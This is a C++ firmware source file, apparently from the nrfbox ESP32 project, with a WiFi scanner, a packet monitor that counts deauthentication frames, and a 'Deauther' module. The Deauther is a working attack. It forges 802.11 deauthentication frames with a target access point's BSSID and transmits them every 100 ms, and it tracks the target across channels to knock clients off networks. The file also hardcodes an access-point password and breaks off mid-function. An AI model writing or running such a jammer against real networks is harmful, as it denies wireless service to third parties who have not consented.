/* ____________________________
   This software is licensed under the MIT License:
   https://github.com/cifertech/nrfbox
   ________________________________________ */

#include "config.h"
#include "graphics.h"
#include "SettingsStore.h"
#include <string.h>
#include <stdio.h>
#include <math.h>
#ifndef M_PI
#define M_PI 3.14159265358979323846
#endif

namespace WifiScanCache {
  static wifi_ap_record_t* g_aps = nullptr;
  static int g_count = 0;
  static uint32_t g_lastMs = 0;
  static constexpr uint32_t kTtlMs = 60000;

  void invalidate() {
    if (g_aps) {
      free(g_aps);
      g_aps = nullptr;
    }
    g_count = 0;
    g_lastMs = 0;
  }

  bool valid() {
    return g_aps && g_count > 0 && (millis() - g_lastMs) < kTtlMs;
  }

  int count() { return g_count; }

  bool getAp(int i, wifi_ap_record_t* out) {
    if (!valid() || !out || i < 0 || i >= g_count) return false;
    *out = g_aps[i];
    return true;
  }

  void updateRssiByBssid(const uint8_t bssid[6], int8_t rssi) {
    if (!g_aps || !bssid) return;
    for (int i = 0; i < g_count; i++) {
      if (memcmp(g_aps[i].bssid, bssid, 6) == 0) {
        g_aps[i].rssi = rssi;
        return;
      }
    }
  }

  void storeFromArduinoScan() {
    invalidate();
    int n = WiFi.scanComplete();
    if (n <= 0) return;
    g_aps = (wifi_ap_record_t*)malloc((size_t)n * sizeof(wifi_ap_record_t));
    if (!g_aps) return;
    g_count = n;
    for (int i = 0; i < n; i++) {
      wifi_ap_record_t ap = {};
      uint8_t* bssid = WiFi.BSSID(i);
      if (bssid) memcpy(ap.bssid, bssid, 6);
      strncpy((char*)ap.ssid, WiFi.SSID(i).c_str(), sizeof(ap.ssid));
      ap.ssid[sizeof(ap.ssid) - 1] = '\0';
      ap.rssi = WiFi.RSSI(i);
      ap.primary = WiFi.channel(i);
      ap.authmode = WiFi.encryptionType(i);
      g_aps[i] = ap;
    }

    qsort(g_aps, (size_t)g_count, sizeof(wifi_ap_record_t),
          [](const void* a, const void* b) -> int {
            return ((const wifi_ap_record_t*)b)->rssi - ((const wifi_ap_record_t*)a)->rssi;
          });
    g_lastMs = millis();
  }

  bool loadApList(wifi_ap_record_t** ap_list, int* network_count) {
    if (!valid() || !ap_list || !network_count) return false;
    if (*ap_list) {
      free(*ap_list);
      *ap_list = nullptr;
    }
    *network_count = g_count;
    *ap_list = (wifi_ap_record_t*)malloc((size_t)g_count * sizeof(wifi_ap_record_t));
    if (!*ap_list) {
      *network_count = 0;
      return false;
    }
    memcpy(*ap_list, g_aps, (size_t)g_count * sizeof(wifi_ap_record_t));
    return true;
  }
}

namespace WifiScan {

int currentIndex = 0;
int currentPage = 0;
bool isDetailView = false;
bool isScanComplete = false;
bool fullRedraw = true;
int lastDrawnIndex = -1;
int lastDrawnPage = -1;

static constexpr int kRssiHistLen = 56;
static int8_t s_rssiHist[kRssiHistLen];
static int s_rssiCount = 0;
static int s_rssiHead = 0;
static uint8_t s_liveBssid[6] = {0};
static char s_liveSsid[33] = "";
static char s_liveBssidStr[18] = "";
static int s_liveChannel = 0;
static bool s_liveOpen = false;
static int s_liveRssi = -100;
static bool s_liveActive = false;
static bool s_liveScanPending = false;
static uint32_t s_liveLastMs = 0;
static uint32_t s_liveScanStartMs = 0;

static int rowsPerPage() { return scanRowsPerPage(); }
static int rowPitch() { return scanListRowPitch(); }

static int totalPages(int count) {
  int r = rowsPerPage();
  if (count <= 0) return 1;
  return (count + r - 1) / r;
}

static void clampPage(int count) {
  int pages = totalPages(count);
  if (currentPage < 0) currentPage = 0;
  if (currentPage >= pages) currentPage = pages - 1;
  int r = rowsPerPage();
  int start = currentPage * r;
  if (currentIndex < start) currentIndex = start;
  if (currentIndex >= start + r) currentIndex = start + r - 1;
  if (currentIndex >= count) currentIndex = count > 0 ? count - 1 : 0;
  if (currentIndex < 0) currentIndex = 0;
  currentPage = count > 0 ? currentIndex / r : 0;
}

static void liveRssiReset() {
  s_rssiCount = 0;
  s_rssiHead = 0;
  s_liveActive = false;
  s_liveScanPending = false;
  memset(s_rssiHist, (int8_t)-100, sizeof(s_rssiHist));
}

static int networkCountCached() {
  if (WifiScanCache::valid()) return WifiScanCache::count();
  int n = WiFi.scanComplete();
  return (n > 0) ? n : 0;
}

static bool networkAt(int idx, wifi_ap_record_t* out) {
  if (!out || idx < 0) return false;
  if (WifiScanCache::getAp(idx, out)) return true;
  int n = WiFi.scanComplete();
  if (n <= 0 || idx >= n) return false;
  uint8_t* bssid = WiFi.BSSID(idx);
  if (!bssid) return false;
  memset(out, 0, sizeof(*out));
  memcpy(out->bssid, bssid, 6);
  strncpy((char*)out->ssid, WiFi.SSID(idx).c_str(), sizeof(out->ssid) - 1);
  out->ssid[sizeof(out->ssid) - 1] = '\0';
  out->rssi = (int8_t)WiFi.RSSI(idx);
  out->primary = (uint8_t)WiFi.channel(idx);
  out->authmode = WiFi.encryptionType(idx);
  return true;
}

static void liveRssiPush(int rssi) {
  s_rssiHist[s_rssiHead] = (int8_t)rssi;
  s_rssiHead = (s_rssiHead + 1) % kRssiHistLen;
  if (s_rssiCount < kRssiHistLen) s_rssiCount++;
}

static void ensureWifiStaReady() {

  wifi_mode_t mode = WIFI_MODE_NULL;
  if (esp_wifi_get_mode(&mode) != ESP_OK) {
    wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
    esp_wifi_init(&cfg);
    esp_wifi_set_storage(WIFI_STORAGE_RAM);
  }
  WiFi.mode(WIFI_STA);
  WiFi.disconnect(true, true);
  delay(80);
  esp_wifi_set_ps(WIFI_PS_NONE);


}

static bool captureScanResults() {
  int n = WiFi.scanComplete();
  if (n <= 0) {
    isScanComplete = false;
    return false;
  }
  WifiScanCache::storeFromArduinoScan();
  isScanComplete = WifiScanCache::valid();
  return isScanComplete;
}

static void startScan() {
  isDetailView = false;
  liveRssiReset();
  s_liveScanPending = false;
  WifiScanCache::invalidate();
  ensureWifiStaReady();
  WiFi.scanDelete();



  (void)WiFi.scanNetworks(true, true, false, 150);
  int phase = 0;
  const uint32_t scanStart = millis();
  const uint32_t scanTimeoutMs = 35000;
  while (true) {
    int n = WiFi.scanComplete();
    int pct = (phase < 50) ? (phase * 100) / 50 : 95;
    drawScanAnimation("WiFi Scan", phase, pct);
    phase++;
    if (n != WIFI_SCAN_RUNNING) {
      if (n > 0) {
        captureScanResults();
      } else {
        isScanComplete = false;
      }
      break;
    }
    if (buttonExitPressed()) {
      WiFi.scanDelete();
      current_screen = 0;
      isScanComplete = false;
      return;
    }
    if (millis() - scanStart > scanTimeoutMs) {

      if (!captureScanResults()) {
        WiFi.scanDelete();
        isScanComplete = false;
      }
      break;
    }
    delay(70);
  }


  if (!isScanComplete) {
    drawScanAnimation("WiFi Scan", phase, 98);
    ensureWifiStaReady();
    int n = WiFi.scanNetworks(false, true, false, 120);
    if (n > 0) {
      WifiScanCache::storeFromArduinoScan();
      isScanComplete = WifiScanCache::valid();
    }
  }

  currentIndex = 0;
  currentPage = 0;
  fullRedraw = true;
  lastDrawnIndex = -1;
  lastDrawnPage = -1;
  setNeoPixelColour(isScanComplete ? "orange" : "0");
}

static void drawListFull(int networkCount) {
  u8g2.clearBuffer();
  uiResetChrome();
  char countText[12];
  snprintf(countText, sizeof(countText), "%d", networkCount);
  drawScreenHeader("WiFi Scan", countText);

  int pages = totalPages(networkCount);
  drawPageBanner(UI_CONTENT_TOP + 8, "Networks", currentPage + 1, pages);

  if (networkCount <= 0) {
    u8g2.setFont(u8g2_font_5x7_tf);
    u8g2.drawStr(10, 60, "No networks found.");
    u8g2.drawStr(10, 72, "LEFT = Rescan");
  } else {
    int r = rowsPerPage();
    int pitch = rowPitch();
    int start = currentPage * r;
    for (int i = 0; i < r; i++) {
      int idx = start + i;
      if (idx >= networkCount) break;
      wifi_ap_record_t ap;
      if (!networkAt(idx, &ap)) break;
      bool isOpen = (ap.authmode == WIFI_AUTH_OPEN);
      int y = UI_CONTENT_TOP + 22 + i * pitch;
      drawWifiListRow(y, idx == currentIndex, (const char*)ap.ssid, ap.rssi,
                      ap.primary, isOpen);
    }
  }
  drawScreenFooter("L rescan  SEL detail");
  displayFlush();
  lastDrawnIndex = currentIndex;
  lastDrawnPage = currentPage;
  fullRedraw = false;
}

static void drawListDirty(int networkCount) {
  if (fullRedraw || lastDrawnPage != currentPage || networkCount <= 0) {
    drawListFull(networkCount);
    return;
  }

  int r = rowsPerPage();
  int pitch = rowPitch();
  int start = currentPage * r;

  auto paintRow = [&](int idx) {
    if (idx < start || idx >= start + r || idx >= networkCount) return;
    wifi_ap_record_t ap;
    if (!networkAt(idx, &ap)) return;
    int row = idx - start;
    int y = UI_CONTENT_TOP + 22 + row * pitch;
    u8g2.setDrawColor(0);
    u8g2.drawBox(2, y - 8, 122, pitch > 11 ? pitch : 11);
    u8g2.setDrawColor(1);
    bool isOpen = (ap.authmode == WIFI_AUTH_OPEN);
    drawWifiListRow(y, idx == currentIndex, (const char*)ap.ssid,
                    ap.rssi, ap.primary, isOpen);
  };

  if (lastDrawnIndex != currentIndex) {
    int prev = lastDrawnIndex;
    paintRow(prev);
    paintRow(currentIndex);
    lastDrawnIndex = currentIndex;
    char countText[12];
    snprintf(countText, sizeof(countText), "%d", networkCount);
    drawScreenHeader("WiFi Scan", countText);
    drawScreenFooter("L rescan  SEL detail");
    displayFlush();
  }
}

static void drawDetails() {
  u8g2.clearBuffer();
  uiResetChrome();
  char rssiHead[12];
  snprintf(rssiHead, sizeof(rssiHead), "%d dBm", s_liveRssi);
  drawScreenHeader("Network", rssiHead);

  char rssiVal[12];
  snprintf(rssiVal, sizeof(rssiVal), "%d", s_liveRssi);
  char chVal[16];
  snprintf(chVal, sizeof(chVal), "%d (%s)", s_liveChannel, wifiChannelBand(s_liveChannel));
  char ssidShow[16];
  strncpy(ssidShow, s_liveSsid, sizeof(ssidShow) - 1);
  ssidShow[sizeof(ssidShow) - 1] = '\0';
  if (strlen(ssidShow) > 14) ssidShow[14] = '\0';
  drawDetailLine(26, "SSID", ssidShow);
  drawDetailBlock(36, "BSSID", s_liveBssidStr);
  drawDetailLine(58, "RSSI", rssiVal);
  drawDetailLine(68, "Band", wifiChannelBand(s_liveChannel));
  drawDetailLine(78, "Chan", chVal);
  drawDetailLine(88, "Enc", s_liveOpen ? "OPEN" : "SECURE");
  drawRssiHistory(4, 94, 120, 18, s_rssiHist, kRssiHistLen, s_rssiHead, s_rssiCount);
  drawScreenFooter("LEFT back  live RSSI");
  displayFlush();
}

static bool readLiveRssiFromScan(int n, int* outRssi) {
  if (!outRssi || n <= 0) return false;
  int ssidBest = -127;
  bool ssidHit = false;
  for (int i = 0; i < n; i++) {
    uint8_t* bssid = WiFi.BSSID(i);
    if (bssid && memcmp(bssid, s_liveBssid, 6) == 0) {
      *outRssi = WiFi.RSSI(i);
      return true;
    }
    if (s_liveSsid[0] && WiFi.SSID(i) == s_liveSsid) {
      int r = WiFi.RSSI(i);
      if (!ssidHit || r > ssidBest) {
        ssidBest = r;
        ssidHit = true;
      }
    }
  }
  if (ssidHit) {
    *outRssi = ssidBest;
    return true;
  }
  return false;
}

static void liveRssiTick() {
  if (!isDetailView || !s_liveActive) return;
  const uint32_t now = millis();
  if (now - s_liveLastMs < 700) return;
  s_liveLastMs = now;


  if (WiFi.scanComplete() == WIFI_SCAN_RUNNING) {
    WiFi.scanDelete();
  }
  s_liveScanPending = false;

  uint8_t ch = (uint8_t)s_liveChannel;
  if (ch == 0) ch = 1;



  int n = WiFi.scanNetworks(false, true, false, 100, ch);
  int found = s_liveRssi;
  if (n > 0 && readLiveRssiFromScan(n, &found)) {
    s_liveRssi = found;
    WifiScanCache::updateRssiByBssid(s_liveBssid, (int8_t)s_liveRssi);
  }

  liveRssiPush(s_liveRssi);
  WiFi.scanDelete();
  drawDetails();
}

void wifiscanSetup() {
  u8g2.setFont(u8g2_font_6x10_tr);
  uiButtonsBegin();

  ensureWifiStaReady();


  startScan();
  drawListFull(networkCountCached());
}

void wifiscanLoop() {
  if (buttonExitPressed() || current_screen == 0) {
    isDetailView = false;
    current_screen = 0;
    return;
  }

  int networkCount = isScanComplete ? networkCountCached() : 0;

  if (uiButtonEdge(BUTTON_UP_PIN)) {
    if (!isDetailView && currentIndex > 0) {
      currentIndex--;
      clampPage(networkCount);
    }
  } else if (uiButtonEdge(BUTTON_DOWN_PIN)) {
    if (!isDetailView && currentIndex < networkCount - 1) {
      currentIndex++;
      clampPage(networkCount);
    }
  } else if (uiButtonEdge(BUTTON_SELECT_PIN) || uiButtonEdge(BTN_PIN_RIGHT)) {
    if (!isDetailView && networkCount > 0) {
      wifi_ap_record_t ap;
      if (networkAt(currentIndex, &ap)) {
        isDetailView = true;
        liveRssiReset();
        memcpy(s_liveBssid, ap.bssid, 6);
        strncpy(s_liveSsid, (const char*)ap.ssid, sizeof(s_liveSsid) - 1);
        s_liveSsid[sizeof(s_liveSsid) - 1] = '\0';
        snprintf(s_liveBssidStr, sizeof(s_liveBssidStr),
                 "%02X:%02X:%02X:%02X:%02X:%02X",
                 ap.bssid[0], ap.bssid[1], ap.bssid[2],
                 ap.bssid[3], ap.bssid[4], ap.bssid[5]);
        s_liveChannel = ap.primary;
        s_liveOpen = (ap.authmode == WIFI_AUTH_OPEN);
        s_liveRssi = ap.rssi;
        liveRssiPush(s_liveRssi);
        s_liveActive = true;

        s_liveLastMs = millis() - 400;
        fullRedraw = true;
      }
    }
  } else if (uiButtonEdge(BTN_PIN_LEFT)) {
    if (isDetailView) {
      isDetailView = false;
      s_liveActive = false;
      s_liveScanPending = false;
      if (WiFi.scanComplete() == WIFI_SCAN_RUNNING) {
        WiFi.scanDelete();
      }
      networkCount = networkCountCached();
      fullRedraw = true;
    } else {
      startScan();
      networkCount = networkCountCached();
    }
  }

  if (isDetailView) {
    if (fullRedraw) {
      fullRedraw = false;
      drawDetails();
    }
    liveRssiTick();
    return;
  }

  if (fullRedraw || lastDrawnPage != currentPage) {
    drawListFull(networkCount);
  } else if (lastDrawnIndex != currentIndex) {
    drawListDirty(networkCount);
  }
}
}

namespace Deauther {

static int deauthRowsPerPage() { return scanRowsPerPage(); }
static int deauthRowPitch() { return scanListRowPitch(); }
int currentIndex = 0;
int listStartIndex = 0;
bool isDetailView = false;
unsigned long scan_StartTime = 0;
const unsigned long scanTimeout = 2000;
bool isScanComplete = false;

uint8_t deauth_frame_default[26] = {
    0xC0, 0x00,
    0x00, 0x00,
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0x00, 0x00,
    0x01, 0x00
};
uint8_t deauth_frame[sizeof(deauth_frame_default)];

uint32_t packet_count = 0;
uint32_t success_count = 0;
uint32_t consecutive_failures = 0;
bool attack_running = false;
wifi_ap_record_t selectedAp;
uint8_t selectedChannel;
int network_count = 0;
wifi_ap_record_t *ap_list = nullptr;
bool scanning = false;
uint32_t last_packet_time = 0;
String lastNeoPixelColour = "0";

void wsl_bypasser_send_raw_frame(const uint8_t *frame_buffer, int size) {
    esp_err_t res = esp_wifi_80211_tx(WIFI_IF_AP, frame_buffer, size, false);
    packet_count++;
    if (res == ESP_OK) {
        success_count++;
        consecutive_failures = 0;
    } else {
        consecutive_failures++;
    }
}

void wsl_bypasser_send_deauth_frame(const wifi_ap_record_t *ap_record, uint8_t chan) {
    esp_wifi_set_channel(chan, WIFI_SECOND_CHAN_NONE);
    memcpy(deauth_frame, deauth_frame_default, sizeof(deauth_frame_default));
    memcpy(&deauth_frame[10], ap_record->bssid, 6);
    memcpy(&deauth_frame[16], ap_record->bssid, 6);
    deauth_frame[26] = 7;
    wsl_bypasser_send_raw_frame(deauth_frame, sizeof(deauth_frame));
}

int compare_ap(const void *a, const void *b) {
    wifi_ap_record_t *ap1 = (wifi_ap_record_t *)a;
    wifi_ap_record_t *ap2 = (wifi_ap_record_t *)b;
    return ap2->rssi - ap1->rssi;
}

void drawScanScreen() {
    if (scanning) {
        u8g2.clearBuffer();
        uiResetChrome();
        drawScreenHeader("Deauther", "LIVE");
        u8g2.setFont(u8g2_font_6x10_tf);
        const char* dots = "Scanning...";
        u8g2.drawStr((UI_W - u8g2.getUTF8Width(dots)) / 2, 56, dots);
        drawProgressBar(20, 68, 88, 6, 50);
        drawScreenFooter("Please wait");
        setNeoPixelColour("white");
        displayFlush();
        return;
    }

    u8g2.clearBuffer();
    uiResetChrome();
    char countText[12];
    snprintf(countText, sizeof(countText), "%d/%d",
             network_count == 0 ? 0 : currentIndex + 1, network_count);
    drawScreenHeader("Deauther", countText);

    const int perPage = deauthRowsPerPage();
    const int pitch = deauthRowPitch();
    int pages = network_count <= 0 ? 1 : (network_count + perPage - 1) / perPage;
    int page = network_count <= 0 ? 0 : currentIndex / perPage;
    drawPageBanner(UI_CONTENT_TOP + 8, "Targets", page + 1, pages);

    if (network_count == 0) {
        u8g2.setFont(u8g2_font_5x7_tf);
        u8g2.drawStr(10, 60, "No networks found.");
    } else {
        for (int i = 0; i < perPage; i++) {
            int idx = i + listStartIndex;
            if (idx >= network_count) break;
            bool isOpen = (ap_list[idx].authmode == WIFI_AUTH_OPEN);
            int y = UI_CONTENT_TOP + 22 + i * pitch;
            drawWifiListRow(y, idx == currentIndex, (const char*)ap_list[idx].ssid,
                            ap_list[idx].rssi, ap_list[idx].primary, isOpen);
        }
    }
    drawScreenFooter("L rescan  SEL attack");

    if (lastNeoPixelColour != "0") {
        setNeoPixelColour("0");
        lastNeoPixelColour = "0";
    }
    displayFlush();
}

bool scanNetworks() {
    scanning = true;
    currentIndex = 0;
    listStartIndex = 0;
    drawScanScreen();


    if (WifiScanCache::loadApList(&ap_list, &network_count)) {
        scanning = false;
        isScanComplete = true;
        drawScanScreen();
        return network_count > 0;
    }

    WiFi.mode(WIFI_STA);
    WiFi.disconnect();
    delay(1);

    network_count = WiFi.scanNetworks();
    if (network_count <= 0) {
        scanning = false;
        drawScanScreen();
        isScanComplete = true;
        return false;
    }

    if (ap_list) free(ap_list);
    ap_list = (wifi_ap_record_t *)malloc(network_count * sizeof(wifi_ap_record_t));
    if (!ap_list) {
        scanning = false;
        drawScanScreen();
        isScanComplete = false;
        return false;
    }

    for (int i = 0; i < network_count; i++) {
        wifi_ap_record_t ap_record = {};
        memcpy(ap_record.bssid, WiFi.BSSID(i), 6);
        strncpy((char*)ap_record.ssid, WiFi.SSID(i).c_str(), sizeof(ap_record.ssid));
        ap_record.rssi = WiFi.RSSI(i);
        ap_record.primary = WiFi.channel(i);
        ap_record.authmode = WiFi.encryptionType(i);
        ap_list[i] = ap_record;
    }
    qsort(ap_list, network_count, sizeof(wifi_ap_record_t), compare_ap);
    WifiScanCache::storeFromArduinoScan();
    scanning = false;
    drawScanScreen();
    isScanComplete = true;
    return true;
}

bool checkApChannel(const uint8_t *bssid, uint8_t *channel) {
    WiFi.mode(WIFI_STA);
    WiFi.disconnect();
    delay(100);

    int n = WiFi.scanNetworks();
    for (int i = 0; i < n; i++) {
        if (memcmp(WiFi.BSSID(i), bssid, 6) == 0) {
            *channel = WiFi.channel(i);
            WiFi.mode(WIFI_AP);
            delay(100);
            return true;
        }
    }

    WiFi.mode(WIFI_AP);
    delay(100);
    return false;
}

void resetWifi() {
    esp_wifi_stop();
    delay(200);
    esp_wifi_start();
    delay(200);
    packet_count = 0;
    success_count = 0;
    consecutive_failures = 0;
}

void drawAttackScreen(bool fullRedraw = true) {
    static String name = "";
    static String authStr = "";
    if (fullRedraw) {
        if (!isDetailView) {
            name = "";
            authStr = "";
        } else if (name.isEmpty()) {
            name = String((char*)selectedAp.ssid).substring(0, 14);
            switch (selectedAp.authmode) {
                case WIFI_AUTH_OPEN: authStr = "OPEN"; break;
                case WIFI_AUTH_WPA_PSK: authStr = "WPA-PSK"; break;
                case WIFI_AUTH_WPA2_PSK: authStr = "WPA2-PSK"; break;
                case WIFI_AUTH_WPA_WPA2_PSK: authStr = "WPA/WPA2"; break;
                default: authStr = "Unknown"; break;
            }
        }
        char channelHead[12];
        snprintf(channelHead, sizeof(channelHead), "CH %d", selectedChannel);
        u8g2.clearBuffer();
        uiResetChrome();
        drawScreenHeader("Deauther", channelHead);
        drawToolbarCues(UI_CONTENT_TOP + 10, attack_running, "DEAUTH");
        drawDetailLine(40, "SSID", name.c_str());
        drawDetailLine(54, "Auth", authStr.c_str());
    } else {
        u8g2.setDrawColor(0);
        u8g2.drawBox(0, 64, UI_W, 50);
        u8g2.setDrawColor(1);
        drawToolbarCues(UI_CONTENT_TOP + 10, attack_running, "DEAUTH");
    }

    String status = attack_running ? "Running" : "Stopped";
    String packets = String(packet_count);
    float success_rate = (packet_count > 0) ? (float)success_count / packet_count * 100 : 0;
    String success = String(success_rate, 0) + "%";

    drawDetailLine(72, "Status", status.c_str());
    drawDetailLine(88, "Packets", packets.c_str());
    drawDetailLine(104, "Success", success.c_str());
    drawScreenFooter(attack_running ? "SEL stops" : "SEL starts");

    setNeoPixelColour(attack_running ? "orange" : "0");
    displayFlush();
}

void handleButtons() {
    if (scanning) return;

    if (uiButtonEdge(BTN_PIN_RIGHT, 120) || uiButtonEdge(BUTTON_SELECT_PIN, 120)) {
        if (!isDetailView && network_count > 0) {
            isDetailView = true;
            selectedAp = ap_list[currentIndex];
            selectedChannel = ap_list[currentIndex].primary;
            drawAttackScreen();
        } else if (isDetailView) {
            bool prev_running = attack_running;
            attack_running = !attack_running;
            if (!attack_running) {
                last_packet_time = 0;
                esp_wifi_stop();
            } else if (!prev_running) {
                esp_wifi_start();
            }
            drawAttackScreen(false);
        }
    }

    if (uiButtonEdge(BUTTON_UP_PIN)) {
        if (!isDetailView && currentIndex > 0) {
            currentIndex--;
            if (currentIndex < listStartIndex) listStartIndex--;
            drawScanScreen();
        }
    } else if (uiButtonEdge(BUTTON_DOWN_PIN)) {
        if (!isDetailView && currentIndex < network_count - 1) {
            currentIndex++;
            if (currentIndex >= listStartIndex + deauthRowsPerPage()) listStartIndex++;
            drawScanScreen();
        }
    } else if (uiButtonEdge(BTN_PIN_LEFT)) {
        if (isDetailView) {
            attack_running = false;
            last_packet_time = 0;
            esp_wifi_stop();
            isDetailView = false;
            drawScanScreen();
        } else {
            WifiScanCache::invalidate();
            scanNetworks();
        }
    }
}

void deautherSetup() {
    uiButtonsBegin();

    setNeoPixelColour("0");
    lastNeoPixelColour = "0";

    WiFi.mode(WIFI_STA);
    WiFi.disconnect();

    esp_err_t ret = nvs_flash_init();
    if (ret == ESP_ERR_NVS_NO_FREE_PAGES || ret == ESP_ERR_NVS_NEW_VERSION_FOUND) {
        ESP_ERROR_CHECK(nvs_flash_erase());
        ret = nvs_flash_init();
    }
    ESP_ERROR_CHECK(ret);

    wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
    ESP_ERROR_CHECK(esp_wifi_init(&cfg));
    ESP_ERROR_CHECK(esp_wifi_set_storage(WIFI_STORAGE_RAM));
    ESP_ERROR_CHECK(esp_wifi_set_mode(WIFI_MODE_AP));
    ESP_ERROR_CHECK(esp_wifi_start());
    ESP_ERROR_CHECK(esp_wifi_set_max_tx_power(82));
    ESP_ERROR_CHECK(esp_wifi_set_ps(WIFI_PS_NONE));

    wifi_config_t ap_config = {};
    strncpy((char*)ap_config.ap.ssid, "nRF-BOX", sizeof(ap_config.ap.ssid));
    ap_config.ap.ssid_len = strlen("nRF-BOX");
    strncpy((char*)ap_config.ap.password, "deauth123", sizeof(ap_config.ap.password));
    ap_config.ap.authmode = WIFI_AUTH_WPA2_PSK;
    ap_config.ap.ssid_hidden = 0;
    ap_config.ap.max_connection = 4;
    ap_config.ap.beacon_interval = 100;
    ESP_ERROR_CHECK(esp_wifi_set_config(WIFI_IF_AP, &ap_config));

    scan_StartTime = millis();
    isScanComplete = false;
    scanNetworks();
}

void deautherLoop() {
    handleButtons();

    unsigned long currentMillis = millis();

    if (attack_running && isDetailView) {
        uint32_t heap = ESP.getFreeHeap();
        if (heap < 80000) {
            attack_running = false;
            last_packet_time = 0;
            esp_wifi_stop();
            drawAttackScreen();
            delay(3000);
            return;
        }

        if (consecutive_failures > 10) {
            resetWifi();
            drawAttackScreen();
            delay(3000);
            return;
        }

        if (currentMillis - last_packet_time >= 100) {
            wsl_bypasser_send_deauth_frame(&selectedAp, selectedChannel);
            last_packet_time = currentMillis;
        }
    }

    static uint32_t last_channel_check = 0;
    if (attack_running && currentMillis - last_channel_check > 15000) {
        uint8_t new_channel;
        if (checkApChannel(selectedAp.bssid, &new_channel)) {
            if (new_channel != selectedChannel) {
                selectedChannel = new_channel;
                wifi_config_t ap_config = {};
                strncpy((char*)ap_config.ap.ssid, "nRF-BOX", sizeof(ap_config.ap.ssid));
                ap_config.ap.ssid_len = strlen("nRF-BOX");
                strncpy((char*)ap_config.ap.password, "deauth123", sizeof(ap_config.ap.password));
                ap_config.ap.authmode = WIFI_AUTH_WPA2_PSK;
                ap_config.ap.ssid_hidden = 0;
                ap_config.ap.max_connection = 4;
                ap_config.ap.beacon_interval = 100;
                ap_config.ap.channel = selectedChannel;
                ESP_ERROR_CHECK(esp_wifi_set_config(WIFI_IF_AP, &ap_config));
            }
        }
        last_channel_check = currentMillis;
    }

    static uint32_t last_status_time = 0;
    if (attack_running && currentMillis - last_status_time > 2000) {
        drawAttackScreen(false);
        last_status_time = currentMillis;
    }
}
}

namespace PacketMonitor {

static constexpr int MAX_CH = 14;
static constexpr int HIST_LEN = 120;
static constexpr int FFT_N = 64;
static constexpr unsigned SAMPLE_PERIOD_US = 200;
static constexpr float SAMPLE_GAIN = 300.0f;

static volatile uint32_t s_pktCounter = 0;
static volatile uint32_t s_deauthCounter = 0;
static volatile int32_t s_rssiSum = 0;

static uint16_t s_history[HIST_LEN];
static uint8_t s_histHead = 0;
static unsigned s_channel = 1;
static bool s_wifiReady = false;
static float s_attenuation = 10.0f;

static float s_sampleBuf[FFT_N];
static float s_mag[FFT_N / 2];

static void IRAM_ATTR wifiPromiscuousCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
  wifi_pkt_rx_ctrl_t ctrl = pkt->rx_ctrl;


  if (type == WIFI_PKT_MGMT &&
      (pkt->payload[0] == 0xA0 || pkt->payload[0] == 0xC0)) {
    s_deauthCounter++;
  }

  if (type == WIFI_PKT_MISC) return;

  s_pktCounter++;
  s_rssiSum += ctrl.rssi;
}

static void applyChannel(unsigned ch) {
  if (ch < 1) ch = MAX_CH;
  if (ch > (unsigned)MAX_CH) ch = 1;
  s_channel = ch;

  Preferences prefs;
  prefs.begin("packetmonitor32", false);
  prefs.putUInt("channel", s_channel);
  prefs.end();

  esp_wifi_set_promiscuous(false);
  esp_wifi_set_channel((uint8_t)s_channel, WIFI_SECOND_CHAN_NONE);
  esp_wifi_set_promiscuous_rx_cb(&wifiPromiscuousCb);
  esp_wifi_set_promiscuous(true);
}

static void ensureWifiMonitor() {

  esp_bt_controller_deinit();

  wifi_mode_t wm = WIFI_MODE_NULL;
  esp_err_t gm = esp_wifi_get_mode(&wm);
  if (gm == ESP_ERR_WIFI_NOT_INIT) {
    wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
    if (esp_wifi_init(&cfg) != ESP_OK) return;
    esp_wifi_set_storage(WIFI_STORAGE_RAM);
    esp_wifi_set_mode(WIFI_MODE_NULL);
    if (esp_wifi_start() != ESP_OK) return;
  } else {
    esp_wifi_set_mode(WIFI_MODE_NULL);

    esp_err_t st = esp_wifi_start();
    if (st != ESP_OK && st != ESP_ERR_WIFI_CONN) {

    }
  }

  wifi_promiscuous_filter_t filt = {};
  filt.filter_mask = WIFI_PROMIS_FILTER_MASK_ALL;
  esp_wifi_set_promiscuous_filter(&filt);
  applyChannel(s_channel);
  s_wifiReady = true;
}

void ptmTeardown() {
  esp_wifi_set_promiscuous(false);
  s_wifiReady = false;
}

static void computeSpectrum(const float* in, float* magOut) {
  float mean = 0.0f;
  for (int i = 0; i < FFT_N; i++) mean += in[i];
  mean /= (float)FFT_N;

  for (int k = 0; k < FFT_N / 2; k++) {
    float re = 0.0f, im = 0.0f;
    for (int n = 0; n < FFT_N; n++) {
      float w = 0.54f - 0.46f * cosf(2.0f * (float)M_PI * (float)n / (float)(FFT_N - 1));
      float v = (in[n] - mean) * w;
      float a = 2.0f * (float)M_PI * (float)k * (float)n / (float)FFT_N;
      re += v * cosf(a);
      im -= v * sinf(a);
    }
    magOut[k] = sqrtf(re * re + im * im);
  }
}

static void drawUi(uint32_t pkts, uint32_t deauths, int rssiAvg) {
  u8g2.clearBuffer();
  uiResetChrome();

  char chHead[8];
  snprintf(chHead, sizeof(chHead), "CH %u", s_channel);
  drawScreenHeader("Pkt Monitor", chHead);

  u8g2.setFont(u8g2_font_5x7_tf);
  char line[28];
  const int y0 = UI_CONTENT_TOP + 8;
  snprintf(line, sizeof(line), "Pkts %lu  Deauth %lu",
           (unsigned long)pkts, (unsigned long)deauths);
  u8g2.drawStr(4, y0, line);
  snprintf(line, sizeof(line), "RSSI %d", rssiAvg);
  u8g2.drawStr(4, y0 + 10, line);


  const int specTop = y0 + 14;
  const int specBottom = 72;
  const int specH = specBottom - specTop;
  drawPanelFrame(2, specTop, UI_W - 4, specH);

  const int plotX = 4;
  const int plotW = UI_W - 8;
  float maxMag = 1.0f;
  for (int i = 1; i < FFT_N / 2; i++) {
    if (s_mag[i] > maxMag) maxMag = s_mag[i];
  }


  float needed = maxMag / 127.0f;
  if (needed < 0.5f) needed = 0.5f;
  if (needed > s_attenuation) s_attenuation = needed;
  else s_attenuation = s_attenuation * 0.92f + needed * 0.08f;

  const int barMax = specH - 8;
  for (int col = 0; col < plotW; col++) {
